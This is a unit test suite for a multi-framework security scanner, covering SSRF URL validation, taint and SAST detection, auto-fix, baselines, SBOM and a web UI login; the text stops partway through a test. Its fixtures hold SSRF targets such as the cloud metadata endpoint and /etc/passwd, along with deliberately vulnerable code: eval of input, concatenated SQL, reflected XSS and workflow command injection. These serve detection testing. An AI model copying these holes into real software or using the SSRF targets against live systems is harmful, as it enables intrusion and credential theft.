import json
import os
import secrets
import subprocess
import sys
import tempfile
import threading
import unittest
import urllib.error
import urllib.request
from contextlib import redirect_stderr, redirect_stdout
from http.server import ThreadingHTTPServer
from io import StringIO
from pathlib import Path
from unittest.mock import patch

from seven_tech_amamn import web_ui
from seven_tech_amamn.access_matrix import extract_access_matrix, generate_laravel_security_tests
from seven_tech_amamn.asvs_checklist import evaluate_asvs_checklist
from seven_tech_amamn.autofix import PatchProposal, apply_proposals, generate_autofix_proposals
from seven_tech_amamn.baseline import filter_against_baseline, save_baseline
from seven_tech_amamn.benchmark import run_benchmark
from seven_tech_amamn.context import ScanContext
from seven_tech_amamn.coordinator import ScanRequest, scan as coordinator_scan
from seven_tech_amamn.cli import main as cli_main
from seven_tech_amamn.devtools import diff_scan_reports, explain_check
from seven_tech_amamn.engine import run_all_scanners, run_audit_with_telemetry
from seven_tech_amamn.history_store import HistoryStore
from seven_tech_amamn.models import Finding
from seven_tech_amamn.monitor import run_passive_monitor
from seven_tech_amamn.notifications import build_webhook_payload
from seven_tech_amamn.onboarding import init_project, run_doctor
from seven_tech_amamn.pr_comment import render_pr_comment
from seven_tech_amamn.precommit import install_precommit_hook, scan_staged_files
from seven_tech_amamn.reporting import build_summary, export_html, export_sarif, export_svg_badge
from seven_tech_amamn.sbom import diff_sboms, export_sbom
from seven_tech_amamn.scanners.cross_file_taint import (
    scan_cross_file_php_taint,
    scan_cross_file_php_taint_context,
)
from seven_tech_amamn.scanners.custom_rules import (
    _is_safe_regex,
    scan_with_custom_rules,
    scan_with_custom_rules_context,
)
from seven_tech_amamn.scanners.frontend_auditor import (
    audit_frontend_templates,
    audit_frontend_templates_context,
)
from seven_tech_amamn.scanners.http_auditor import _SafeRedirectHandler, validate_http_url, validate_local_url
from seven_tech_amamn.scanners.php_taint import scan_php_taint_context, scan_php_taint_directory
from seven_tech_amamn.scanners.sast_scanner import scan_source_content
from seven_tech_amamn.scanners.sca_scanner import _save_cache_atomic, collect_dependencies


class SevenTechAmamnTestSuite(unittest.TestCase):
    def test_benchmark_perfect_score(self) -> None:
        result = run_benchmark()
        self.assertGreaterEqual(result["total_cases"], 35)
        self.assertEqual(result["FP"], 0)
        self.assertEqual(result["FN"], 0)
        self.assertEqual(result["precision"], 1.0)
        self.assertEqual(result["recall"], 1.0)
        self.assertEqual(result["f1_score"], 1.0)

    def test_structural_lexer_ignores_php_and_js_comments_and_strings(self) -> None:
        php_code = '<?php\n/*\n eval($x);\n shell_exec($cmd);\n*/\n$doc = "never call eval($x) or system($y)";\n'
        js_code = '/* eval(foo); */\nconst msg = "do not use eval(bar) or innerHTML = x";\n'
        self.assertEqual(scan_source_content(php_code, "doc.php"), [])
        self.assertEqual(scan_source_content(js_code, "doc.js"), [])

    def test_url_validation_and_ssrf_protection(self) -> None:
        self.assertEqual(validate_http_url("http://127.0.0.1:8000/app", resolve_dns=False).hostname, "127.0.0.1")
        self.assertEqual(validate_http_url("https://example.com", resolve_dns=False).hostname, "example.com")
        for blocked in (
            "file:///etc/passwd",
            "http://169.254.169.254/latest/meta-data/",
            "http://10.0.0.1/admin",
            "http://192.168.1.1/",
            "http://172.16.0.5/",
        ):
            with self.assertRaises(ValueError):
                validate_http_url(blocked, resolve_dns=False)

        # Verify redirect handler blocks SSRF redirects
        handler = _SafeRedirectHandler(allow_localhost=False)
        with self.assertRaises(ValueError):
            handler.redirect_request(None, None, 302, "Found", {}, "http://169.254.169.254/latest/meta-data/")

    def test_custom_rules_yaml_autofix_history_and_pr_comment(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            root = Path(tmpdir)
            (root / "app" / "Models").mkdir(parents=True)
            (root / "app" / "Http" / "Controllers").mkdir(parents=True)
            (root / "resources" / "views").mkdir(parents=True)
            (root / "public").mkdir(parents=True)
            (root / "artisan").write_text("#!/usr/bin/env php\n", encoding="utf-8")

            # Custom YAML rule
            (root / ".amamn.yml").write_text(
                "rules:\n"
                "  - id: forbid-dd-debug\n"
                "    severity: Medium\n"
                "    cwe: CWE-489\n"
                "    extensions: [.php]\n"
                "    pattern: \\bdd\\s*\\(\n"
                "    message: استخدام dd() للتصحيح في الكود.\n"
                "    recommendation: احذف dd() قبل النشر.\n",
                encoding="utf-8",
            )
            (root / "app" / "Models" / "Item.php").write_text(
                "<?php class Item { protected $guarded = []; }\n", encoding="utf-8"
            )
            (root / "app" / "Http" / "Controllers" / "ItemController.php").write_text(
                "<?php class ItemController {\n"
                "  public function destroy($item) { dd($item); $item->delete(); }\n"
                "  public function upload($r) { $r->file('f')->storeAs('u', $r->file('f')->getClientOriginalName()); }\n"
                "}\n",
                encoding="utf-8",
            )
            (root / "resources" / "views" / "form.blade.php").write_text(
                '<script src="https://cdn.example.com/lib.js"></script>\n'
                '<form method="POST" action="/save"><input name="x"></form>\n',
                encoding="utf-8",
            )
            (root / ".env").write_text("APP_DEBUG=true\nDB_PASSWORD=password\n", encoding="utf-8")
            (root / "public" / ".htaccess").write_text("RewriteEngine On\n", encoding="utf-8")

            findings = run_all_scanners(project_path=str(root), offline=True, skip_git=True)
            checks = {f.check for f in findings}

            self.assertIn("forbid-dd-debug", checks)
            self.assertIn("laravel-mass-assignment-guarded-empty", checks)
            self.assertIn("laravel-missing-explicit-authz", checks)
            self.assertIn("laravel-unsafe-upload-filename", checks)
            self.assertIn("external-script-missing-sri", checks)
            self.assertIn("blade-post-form-missing-csrf", checks)
            self.assertIn("htaccess-directory-listing", checks)

            # Auto-Fix preview & apply
            proposals = generate_autofix_proposals(str(root), findings)
            self.assertGreaterEqual(len(proposals), 3)
            applied = apply_proposals(proposals)
            self.assertEqual(applied, len(proposals))
            self.assertIn("@csrf", (root / "resources" / "views" / "form.blade.php").read_text(encoding="utf-8"))
            self.assertIn("Options -Indexes", (root / "public" / ".htaccess").read_text(encoding="utf-8"))
            self.assertIn(".env", (root / ".gitignore").read_text(encoding="utf-8"))

            # Baseline filtering
            baseline_file = root / "baseline.json"
            save_baseline(findings, str(baseline_file))
            new_findings, suppressed = filter_against_baseline(findings, str(baseline_file))
            self.assertEqual(len(new_findings), 0)
            self.assertEqual(suppressed, len(findings))

            # SQLite Metadata HistoryStore
            summary = build_summary(None, str(root), findings)
            db_file = root / "history.db"
            store = HistoryStore(db_path=str(db_file))
            row_id = store.record_scan(summary)
            self.assertGreater(row_id, 0)
            recent = store.list_recent(limit=5)
            self.assertEqual(len(recent), 1)
            self.assertEqual(recent[0]["findings_count"], len(findings))

            # Bilingual White-Label HTML + SARIF + PR Comment
            html_en = root / "report_en.html"
            sarif_out = root / "report.sarif"
            export_html(summary, str(html_en), company_name="Seven Tech", lang="en", project_name="Academy")
            export_sarif(findings, str(sarif_out))
            en_text = html_en.read_text(encoding="utf-8")
            self.assertIn('dir="ltr"', en_text)
            self.assertIn("Seven Tech", en_text)
            self.assertIn("Academy", en_text)

            pr_md = render_pr_comment(summary)
            self.assertIn("<!-- seven-tech-amamn-pr-report -->", pr_md)
            self.assertIn("Seven Tech Amamn", pr_md)

            sarif_data = json.loads(sarif_out.read_text(encoding="utf-8"))
            self.assertEqual(sarif_data["version"], "2.1.0")

    def test_production_profile_matrix_gentests_and_asvs(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            root = Path(tmpdir)
            (root / "routes").mkdir(parents=True)
            (root / ".env.production").write_text(
                "APP_ENV=local\nAPP_DEBUG=true\nAPP_URL=http://demo.test\nDB_USERNAME=root\n",
                encoding="utf-8",
            )
            (root / "php.ini").write_text("display_errors = On\nexpose_php = On\n", encoding="utf-8")
            (root / "nginx.conf").write_text("ssl_protocols TLSv1 TLSv1.2;\n", encoding="utf-8")
            (root / "routes" / "api.php").write_text(
                "<?php\nRoute::middleware(['auth:sanctum'])->group(function () {\n"
                "    Route::post('/orders', [OrderController::class, 'store']);\n"
                "});\n",
                encoding="utf-8",
            )

            findings = run_all_scanners(project_path=str(root), offline=True, skip_git=True, profile="production")
            checks = {f.check for f in findings}
            self.assertIn("prod-app-debug-true", checks)
            self.assertIn("prod-app-env-not-production", checks)
            self.assertIn("prod-app-url-not-https", checks)
            self.assertIn("prod-db-privileged-user", checks)
            self.assertIn("prod-session-secure-cookie-disabled", checks)
            self.assertIn("prod-php-display-errors-on", checks)
            self.assertIn("prod-nginx-legacy-tls", checks)

            matrix = extract_access_matrix(str(root))
            self.assertEqual(len(matrix), 1)
            self.assertEqual(matrix[0]["uri"], "/api/orders")
            self.assertTrue(matrix[0]["mutating"])

            test_code = generate_laravel_security_tests(str(root))
            self.assertIn("class AmamnSecurityAuthorizationTest", test_code)
            self.assertIn("postJson('/api/orders'", test_code)
            self.assertIn("test_idor_cross_user_access_template", test_code)

            asvs = evaluate_asvs_checklist(findings)
            self.assertGreater(asvs["auto_fail"], 0)
            self.assertGreater(asvs["manual_review"], 0)
            self.assertEqual(len(asvs["items"]), 10)

    def test_v2_cross_file_taint_multi_frameworks_portfolio_signoff_and_webhook(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            root = Path(tmpdir)
            # 1. Cross-file PHP Taint (Controller -> Service)
            (root / "UserService.php").write_text(
                "<?php class UserService {\n"
                "  public function findUnsafe($term) {\n"
                "    return DB::raw('SELECT * FROM users WHERE name=' . $term);\n"
                "  }\n"
                "}\n",
                encoding="utf-8",
            )
            (root / "UserController.php").write_text(
                "<?php class UserController {\n"
                "  public function search($request, $svc) {\n"
                "    $q = $request->input('q');\n"
                "    return $svc->findUnsafe($q);\n"
                "  }\n"
                "}\n",
                encoding="utf-8",
            )
            # 2. Multi-frameworks: Next.js + Express + Django + WordPress
            (root / "package.json").write_text('{"dependencies":{"next":"14.0.0","express":"4.19.0"}}', encoding="utf-8")
            (root / "next.config.mjs").write_text("export default { images: { dangerouslyAllowSVG: true } };\n", encoding="utf-8")
            (root / ".env.local").write_text("NEXT_PUBLIC_STRIPE_SECRET_KEY=sk_live_demo123456\n", encoding="utf-8")
            (root / "server.js").write_text("const app = express();\napp.get('/q', (req, res) => res.send(req.query.name));\n", encoding="utf-8")
            (root / "settings.py").write_text("DEBUG = True\nALLOWED_HOSTS = ['*']\nCSRF_COOKIE_SECURE = False\n", encoding="utf-8")
            (root / "views.py").write_text("from django.utils.safestring import mark_safe\nx = mark_safe(user_html)\n", encoding="utf-8")
            (root / "wp-config.php").write_text("<?php define('WP_DEBUG', true);\n", encoding="utf-8")
            (root / "plugin.php").write_text("<?php $wpdb->get_results('SELECT * FROM t WHERE id=' . $id);\n", encoding="utf-8")

            findings = run_all_scanners(project_path=str(root), offline=True, skip_git=True)
            checks = {f.check for f in findings}
            self.assertIn("cross-file-taint-flow", checks)
            self.assertIn("nextjs-public-secret-env", checks)
            self.assertIn("nextjs-dangerously-allow-svg", checks)
            self.assertIn("express-missing-helmet", checks)
            self.assertIn("express-reflected-xss", checks)
            self.assertIn("django-debug-true", checks)
            self.assertIn("django-allowed-hosts-wildcard", checks)
            self.assertIn("django-insecure-cookie-setting", checks)
            self.assertIn("django-mark-safe-xss", checks)
            self.assertIn("wordpress-wp-debug-true", checks)
            self.assertIn("wordpress-file-edit-allowed", checks)
            self.assertIn("wordpress-wpdb-unprepared-sql", checks)

            # 3. Portfolio + ASVS Sign-off + HTML inclusion + Webhook payload
            summary = build_summary(None, str(root), findings)
            store = HistoryStore(db_path=str(root / "team.db"))
            store.record_scan(summary)
            portfolio = store.get_portfolio()
            self.assertEqual(len(portfolio), 1)
            self.assertEqual(portfolio[0]["total_scans"], 1)

            store.save_asvs_signoff(root.name, "V4.2", "Eng. Diaa", "Verified manually")
            signoffs = store.get_asvs_signoffs(root.name)
            self.assertEqual(signoffs["V4.2"]["signed_by"], "Eng. Diaa")

            asvs = evaluate_asvs_checklist(findings)
            for it in asvs["items"]:
                if it["id"] in signoffs:
                    it["signed_by"] = signoffs[it["id"]]["signed_by"]
            html_out = root / "signed_report.html"
            export_html(summary, str(html_out), asvs=asvs)
            self.assertIn("SIGNED (Eng. Diaa)", html_out.read_text(encoding="utf-8"))

            payload = build_webhook_payload(summary, project_name="DemoApp")
            self.assertIn("DemoApp", payload["text"])
            self.assertEqual(payload["amamn_summary"]["findings_count"], len(findings))

    def test_init_and_doctor_commands(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            root = Path(tmpdir)
            (root / "artisan").write_text("#!/usr/bin/env php\n", encoding="utf-8")
            res = init_project(str(root), with_ci=True)
            self.assertIn("Laravel", res["detected_stacks"])
            self.assertIn(".amamn.yml", res["created_files"])
            self.assertIn(".github/workflows/amamn-pr-gate.yml", res["created_files"])
            self.assertTrue((root / ".amamn.yml").exists())
            self.assertTrue((root / ".github" / "workflows" / "amamn-pr-gate.yml").exists())

        doc = run_doctor(check_network=False)
        self.assertTrue(doc["overall_healthy"])
        self.assertEqual(doc["benchmark_f1"], 1.0)

    def test_v24_sbom_openapi_precommit_hook_and_svg_badge(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            root = Path(tmpdir)
            (root / ".git" / "hooks").mkdir(parents=True)
            (root / "requirements.txt").write_text("requests==2.31.0\nflask==3.0.0\n", encoding="utf-8")
            (root / "openapi.json").write_text(
                json.dumps(
                    {
                        "openapi": "3.0.3",
                        "servers": [{"url": "http://api.example.com"}],
                        "paths": {"/users": {"post": {"summary": "Create user"}}},
                    }
                ),
                encoding="utf-8",
            )

            # 1. OpenAPI auditor
            findings = run_all_scanners(project_path=str(root), offline=True, skip_git=True)
            checks = {f.check for f in findings}
            self.assertIn("openapi-http-server", checks)
            self.assertIn("openapi-missing-security-schemes", checks)
            self.assertIn("openapi-unauthenticated-mutation", checks)

            # 2. CycloneDX 1.5 SBOM
            sbom_out = root / "sbom.cdx.json"
            sbom = export_sbom(str(root), str(sbom_out))
            self.assertEqual(sbom["bomFormat"], "CycloneDX")
            self.assertEqual(sbom["specVersion"], "1.5")
            self.assertEqual(len(sbom["components"]), 2)
            self.assertTrue(sbom_out.exists())

            # 3. Pre-commit hook installation
            hook_path = install_precommit_hook(str(root))
            self.assertTrue(hook_path.exists())
            self.assertIn("pre-commit", hook_path.read_text(encoding="utf-8"))

            # 4. SVG Security Score Badge
            summary = build_summary(None, str(root), findings)
            badge_out = root / "badge.svg"
            export_svg_badge(summary, str(badge_out))
            svg = badge_out.read_text(encoding="utf-8")
            self.assertIn("<svg", svg)
            self.assertIn("Seven Tech Amamn", svg)

    def test_v26_security_hardening_regressions(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            base = Path(tmpdir)
            proj = base / "proj"
            proj.mkdir()

            # 1. Auto-Fix symlink escape blocked
            outside = base / "outside_secret.txt"
            outside.write_text("APP_DEBUG=true\n", encoding="utf-8")
            symlink_env = proj / ".env.production"
            os.symlink(outside, symlink_env)
            proposals = generate_autofix_proposals(str(proj), [])
            self.assertEqual(proposals, [])
            with self.assertRaises(ValueError):
                apply_proposals(
                    [PatchProposal(str(symlink_env), "test", "desc", "", "overwritten")],
                    project_path=str(proj),
                )
            self.assertEqual(outside.read_text(encoding="utf-8"), "APP_DEBUG=true\n")

            # 2. Pre-commit reads Git index (git show :path), NOT unstaged working tree
            git_proj = base / "git_proj"
            git_proj.mkdir()
            subprocess.run(["git", "init", "-q"], cwd=str(git_proj), check=True)
            vuln_file = git_proj / "app.php"
            vuln_file.write_text("<?php eval($user_input);\n", encoding="utf-8")
            subprocess.run(["git", "add", "app.php"], cwd=str(git_proj), check=True)
            # Clean working tree WITHOUT re-staging — pre-commit MUST still catch staged eval()
            vuln_file.write_text("<?php echo 'clean';\n", encoding="utf-8")
            staged_hits = scan_staged_files(str(git_proj))
            self.assertTrue(any(f.check == "dangerous-eval" for f in staged_hits))

            # 3. Baseline catches severity escalation on same line
            low_f = Finding("sast", "weak-hash-algorithm", "Low", "CWE-328", "A02", "m", "r", "a.php", 10)
            crit_f = Finding("sast", "weak-hash-algorithm", "Critical", "CWE-328", "A02", "m", "r", "a.php", 10)
            bf = base / "base.json"
            save_baseline([low_f], str(bf))
            new_f, suppressed = filter_against_baseline([crit_f], str(bf))
            self.assertEqual(len(new_f), 1)
            self.assertEqual(suppressed, 0)

            # 4. Empty folder gets NOT_ASSESSED (0 AUTO_PASS) in ASVS
            empty_dir = base / "empty"
            empty_dir.mkdir()
            asvs_empty = evaluate_asvs_checklist([], project_path=str(empty_dir))
            self.assertEqual(asvs_empty["auto_pass"], 0)
            self.assertEqual(asvs_empty["not_assessed"], 8)

            # 5. SCA parses pyproject.toml pinned deps via tomllib
            (empty_dir / "pyproject.toml").write_text('[project]\ndependencies = ["django==4.2.1"]\n', encoding="utf-8")
            deps = collect_dependencies(str(empty_dir))
            self.assertIn(("PyPI", "django", "4.2.1", "pyproject.toml"), deps)

            # 6. VS Code extension enforces Workspace Trust & application scope
            vsc_pkg = json.loads(
                (Path(__file__).resolve().parent.parent / "vscode-extension" / "package.json").read_text(encoding="utf-8")
            )
            self.assertFalse(vsc_pkg["capabilities"]["untrustedWorkspaces"]["supported"])
            self.assertEqual(vsc_pkg["contributes"]["configuration"]["properties"]["amamn.cliCommand"]["scope"], "application")

    def test_v27_ui_auth_no_html_token_partial_results_and_redos(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            base = Path(tmpdir)

            # 1. Partial results when optional URL fails (SSRF blocked) + source still scanned
            proj = base / "p"
            proj.mkdir()
            (proj / "bad.php").write_text("<?php eval($x);\n", encoding="utf-8")
            findings = run_all_scanners(
                target_url="http://169.254.169.254/latest/meta-data/",
                project_path=str(proj),
                offline=True,
                skip_git=True,
            )
            checks = {f.check for f in findings}
            self.assertIn("http-target-unreachable", checks)
            self.assertIn("dangerous-eval", checks)

            # 2. Baseline distinguishes different evidence on the exact same line & severity
            f1 = Finding("sast", "hardcoded-secret", "Critical", "CWE-798", "A07", "evidence A", "r", "a.php", 5)
            f2 = Finding("sast", "hardcoded-secret", "Critical", "CWE-798", "A07", "evidence B", "r", "a.php", 5)
            bf = base / "b.json"
            save_baseline([f1], str(bf))
            rem, sup = filter_against_baseline([f2], str(bf))
            self.assertEqual(len(rem), 1)
            self.assertEqual(sup, 0)

            # 3. ReDoS guard rejects nested quantifiers
            self.assertFalse(_is_safe_regex("(a+)+$"))
            self.assertTrue(_is_safe_regex(r"\bdd\s*\("))

            # 4. Pre-commit -z catches special filenames with spaces/quotes
            gp = base / "g"
            gp.mkdir()
            subprocess.run(["git", "init", "-q"], cwd=str(gp), check=True)
            special = gp / "my 'file' name.php"
            special.write_text("<?php eval($x);\n", encoding="utf-8")
            subprocess.run(["git", "add", "--", special.name], cwd=str(gp), check=True)
            self.assertTrue(any(f.check == "dangerous-eval" for f in scan_staged_files(str(gp))))

            # 5. Web UI: GET / NEVER leaks token, /api/history returns 401 unauthenticated, login sets HttpOnly cookie
            ui_key = secrets.token_urlsafe(16)
            web_ui.HISTORY_STORE = HistoryStore(db_path=str(base / "ui.db"))
            web_ui.REQUIRED_API_KEY = ui_key
            server = ThreadingHTTPServer(("127.0.0.1", 0), web_ui.AuditorRequestHandler)
            port = server.server_address[1]
            web_ui.BOUND_PORT = port
            t = threading.Thread(target=server.serve_forever, daemon=True)
            t.start()
            direct_opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
            try:
                with direct_opener.open(f"http://127.0.0.1:{port}/", timeout=5) as resp:
                    html_page = resp.read().decode("utf-8")
                    self.assertNotIn(ui_key, html_page)

                with self.assertRaises(urllib.error.HTTPError) as ctx:
                    direct_opener.open(f"http://127.0.0.1:{port}/api/history", timeout=5)
                self.assertEqual(ctx.exception.code, 401)
                ctx.exception.close()

                login_req = urllib.request.Request(
                    f"http://127.0.0.1:{port}/api/auth/login",
                    data=json.dumps({"token": ui_key}).encode("utf-8"),
                    headers={"Content-Type": "application/json"},
                    method="POST",
                )
                with direct_opener.open(login_req, timeout=5) as lresp:
                    set_cookie = lresp.headers.get("Set-Cookie", "")
                    self.assertIn("HttpOnly", set_cookie)
                    self.assertIn("SameSite=Strict", set_cookie)
                    cookie_pair = set_cookie.split(";", 1)[0]

                auth_req = urllib.request.Request(
                    f"http://127.0.0.1:{port}/api/history",
                    headers={"Cookie": cookie_pair},
                )
                with direct_opener.open(auth_req, timeout=5) as aresp:
                    self.assertEqual(aresp.status, 200)
            finally:
                server.shutdown()
                server.server_close()

            # 6. Packaged CI template enforces --strict-sca
            tpl_text = (
                Path(__file__).resolve().parent.parent
                / "src"
                / "seven_tech_amamn"
                / "templates"
                / "github-pr-gate.yml"
            ).read_text(encoding="utf-8")
            self.assertIn("--strict-sca", tpl_text)

    def test_v28_scan_context_telemetry_multi_lockfiles_and_atomic_cache(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            root = Path(tmpdir)
            (root / "apps" / "web").mkdir(parents=True)
            (root / "src.php").write_text("<?php echo 'ok';\n", encoding="utf-8")

            # 1. ScanContext single-walk + lazy caching
            ctx = ScanContext(str(root))
            php_entries = ctx.files_with_extensions({".php"})
            self.assertEqual(len(php_entries), 1)
            self.assertEqual(ctx.read_text(php_entries[0]), "<?php echo 'ok';\n")

            # 2. Multi-lockfile SCA (pyproject.toml via tomllib, poetry.lock, uv.lock, Pipfile.lock, yarn.lock, pnpm-lock.yaml, monorepo)
            (root / "pyproject.toml").write_text(
                '[project]\ndependencies = ["fastapi==0.110.0"]\n', encoding="utf-8"
            )
            (root / "poetry.lock").write_text(
                '[[package]]\nname = "uvicorn"\nversion = "0.29.0"\n', encoding="utf-8"
            )
            (root / "uv.lock").write_text(
                '[[package]]\nname = "httpx"\nversion = "0.27.0"\n', encoding="utf-8"
            )
            (root / "Pipfile.lock").write_text(
                json.dumps({"default": {"celery": {"version": "==5.3.6"}}}), encoding="utf-8"
            )
            (root / "yarn.lock").write_text(
                '"lodash@^4.17.21":\n  version "4.17.21"\n', encoding="utf-8"
            )
            (root / "pnpm-lock.yaml").write_text(
                "packages:\n  /axios@1.6.8:\n    resolution: {}\n", encoding="utf-8"
            )
            (root / "apps" / "web" / "package-lock.json").write_text(
                json.dumps({"packages": {"node_modules/react": {"version": "18.3.1"}}}), encoding="utf-8"
            )

            deps = {(eco, name, ver) for eco, name, ver, _ in collect_dependencies(str(root))}
            self.assertIn(("PyPI", "fastapi", "0.110.0"), deps)
            self.assertIn(("PyPI", "uvicorn", "0.29.0"), deps)
            self.assertIn(("PyPI", "httpx", "0.27.0"), deps)
            self.assertIn(("PyPI", "celery", "5.3.6"), deps)
            self.assertIn(("npm", "lodash", "4.17.21"), deps)
            self.assertIn(("npm", "axios", "1.6.8"), deps)
            self.assertIn(("npm", "react", "18.3.1"), deps)

            # 3. Telemetry returns per-scanner duration_ms and status
            _, telemetry = run_audit_with_telemetry(project_path=str(root), offline=True, skip_git=True)
            names = {t.name for t in telemetry}
            self.assertIn("sast", names)
            self.assertIn("sca", names)
            self.assertTrue(all(t.status in ("ok", "skipped") and t.duration_ms >= 0.0 for t in telemetry))

            # 4. Atomic XDG cache writes with 0600 permissions
            cache_file = root / "xdg" / "osv_cache.json"
            _save_cache_atomic(cache_file, {"GHSA-test": {"id": "GHSA-test"}})
            self.assertTrue(cache_file.exists())
            self.assertEqual(cache_file.stat().st_mode & 0o777, 0o600)

    def test_v30_coordinator_cache_suppressions_sbom_diff_and_monitor(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            root = Path(tmpdir)
            proj = root / "app"
            proj.mkdir()
            (proj / "bad.php").write_text("<?php eval($x);\n", encoding="utf-8")
            cache_dir = str(root / "cache")

            # 1. Run 1 populates per-file SAST cache; Run 2 hits cache
            r1 = coordinator_scan(
                ScanRequest(project_path=str(proj), offline=True, skip_git=True, jobs=2, cache_dir=cache_dir)
            )
            self.assertEqual(r1.metrics["cache_misses"], 1)
            self.assertEqual(r1.metrics["cache_hits"], 0)
            self.assertTrue(any(f.check == "dangerous-eval" for f in r1.findings))

            r2 = coordinator_scan(
                ScanRequest(project_path=str(proj), offline=True, skip_git=True, jobs=2, cache_dir=cache_dir)
            )
            self.assertEqual(r2.metrics["cache_hits"], 1)
            self.assertEqual(r2.metrics["cache_misses"], 0)
            self.assertEqual([f.check for f in r1.findings], [f.check for f in r2.findings])

            # 2. Governed suppressions: expired suppression triggers strict_failed + policy warning
            sup_file = root / "suppressions.json"
            sup_file.write_text(
                json.dumps(
                    {
                        "suppressions": [
                            {
                                "check": "dangerous-eval",
                                "location": "bad.php",
                                "reason": "Legacy parser",
                                "owner": "sec-team",
                                "issue": "SEC-101",
                                "expires": "2020-01-01",
                            }
                        ]
                    }
                ),
                encoding="utf-8",
            )
            r3 = coordinator_scan(
                ScanRequest(
                    project_path=str(proj),
                    offline=True,
                    skip_git=True,
                    strict=True,
                    cache_dir=cache_dir,
                    suppressions_path=str(sup_file),
                )
            )
            self.assertTrue(r3.strict_failed)
            self.assertTrue(any(f.check == "expired-suppression" for f in r3.findings))

            # 3. SBOM diff detects added, removed, and changed versions
            old_sbom = root / "old.cdx.json"
            new_sbom = root / "new.cdx.json"
            old_sbom.write_text(
                json.dumps({"components": [{"name": "a", "version": "1.0"}, {"name": "b", "version": "2.0"}]}),
                encoding="utf-8",
            )
            new_sbom.write_text(
                json.dumps({"components": [{"name": "a", "version": "1.1"}, {"name": "c", "version": "3.0"}]}),
                encoding="utf-8",
            )
            diff = diff_sboms(str(old_sbom), str(new_sbom))
            self.assertEqual(diff["added_count"], 1)
            self.assertEqual(diff["removed_count"], 1)
            self.assertEqual(diff["changed_count"], 1)

            # 4. Passive monitor strictly enforces allowlist
            with self.assertRaises(ValueError):
                run_passive_monitor(["https://unlisted.example.com"], {"allowed.example.com"})

    def test_delta_scan_is_explicitly_partial_and_never_full_coverage(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            root = Path(tmpdir)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            subprocess.run(["git", "config", "user.email", "tests@example.invalid"], cwd=root, check=True)
            subprocess.run(["git", "config", "user.name", "Test Runner"], cwd=root, check=True)
            (root / "safe.php").write_text("<?php echo 'safe';\n", encoding="utf-8")
            subprocess.run(["git", "add", "safe.php"], cwd=root, check=True)
            subprocess.run(["git", "commit", "-qm", "baseline"], cwd=root, check=True)
            (root / "changed.php").write_text("<?php eval($input);\n", encoding="utf-8")
            subprocess.run(["git", "add", "changed.php"], cwd=root, check=True)
            subprocess.run(["git", "commit", "-qm", "changed source"], cwd=root, check=True)

            result = coordinator_scan(
                ScanRequest(
                    project_path=str(root),
                    offline=True,
                    skip_git=True,
                    changed_ref="HEAD~1",
                    use_cache=False,
                )
            )

            self.assertEqual(result.scope, "delta")
            self.assertEqual(result.base_ref, "HEAD~1")
            self.assertTrue(result.is_partial)
            sast = next(item for item in result.telemetry if item.name == "sast")
            self.assertEqual(sast.coverage, "delta")
            self.assertIn("changed since HEAD~1", sast.reason or "")
            self.assertEqual(sast.to_telemetry_dict()["coverage"], "delta")

            strict_result = coordinator_scan(
                ScanRequest(
                    project_path=str(root),
                    offline=True,
                    skip_git=True,
                    changed_ref="HEAD~1",
                    use_cache=False,
                    strict=True,
                )
            )
            self.assertTrue(strict_result.strict_failed)

            summary = build_summary(
                None,
                str(root),
                result.findings,
                scanner_telemetry=[item.to_telemetry_dict() for item in result.telemetry],
                scan_scope=result.scope,
                is_partial=result.is_partial,
                base_ref=result.base_ref,
            )
            self.assertTrue(summary["is_partial"])
            self.assertEqual(summary["scan_scope"], "delta")

    def test_cli_never_persists_partial_delta_as_a_baseline_or_history(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            root = Path(tmpdir)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            subprocess.run(["git", "config", "user.email", "tests@example.invalid"], cwd=root, check=True)
            subprocess.run(["git", "config", "user.name", "Test Runner"], cwd=root, check=True)
            (root / "safe.php").write_text("<?php echo 'safe';\n", encoding="utf-8")
            subprocess.run(["git", "add", "safe.php"], cwd=root, check=True)
            subprocess.run(["git", "commit", "-qm", "baseline"], cwd=root, check=True)
            (root / "changed.php").write_text("<?php eval($input);\n", encoding="utf-8")
            subprocess.run(["git", "add", "changed.php"], cwd=root, check=True)
            subprocess.run(["git", "commit", "-qm", "changed source"], cwd=root, check=True)

            baseline = root / "baseline.json"
            history = root / "history.db"
            stderr = StringIO()
            with patch.object(
                sys,
                "argv",
                [
                    "seven-tech-amamn",
                    "scan",
                    "--path",
                    str(root),
                    "--offline",
                    "--skip-git",
                    "--changed",
                    "HEAD~1",
                    "--save-baseline",
                    str(baseline),
                    "--record-history",
                    "--db-path",
                    str(history),
                    "--format",
                    "json",
                ],
            ), redirect_stdout(StringIO()), redirect_stderr(stderr):
                with self.assertRaises(SystemExit) as exited:
                    cli_main()

            self.assertEqual(exited.exception.code, 1)
            self.assertFalse(baseline.exists())
            self.assertFalse(history.exists())
            self.assertIn("جزئية", stderr.getvalue())

    def test_v31_iac_k8s_terraform_gha_entropy_and_backup(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            root = Path(tmpdir)
            (root / ".github" / "workflows").mkdir(parents=True)
            (root / "deploy").mkdir()

            # 1. Kubernetes manifest
            (root / "deploy" / "pod.yaml").write_text(
                "apiVersion: v1\nkind: Pod\nspec:\n  hostNetwork: true\n  containers:\n"
                "    - name: app\n      securityContext:\n        privileged: true\n        runAsUser: 0\n",
                encoding="utf-8",
            )
            # 2. Terraform file
            (root / "deploy" / "db.tf").write_text(
                'resource "aws_db_instance" "main" {\n  publicly_accessible = true\n  storage_encrypted = false\n}\n',
                encoding="utf-8",
            )
            # 3. GitHub Actions workflow
            (root / ".github" / "workflows" / "bad.yml").write_text(
                "permissions: write-all\njobs:\n  t:\n    steps:\n      - run: echo ${{ github.event.pull_request.title }}\n",
                encoding="utf-8",
            )
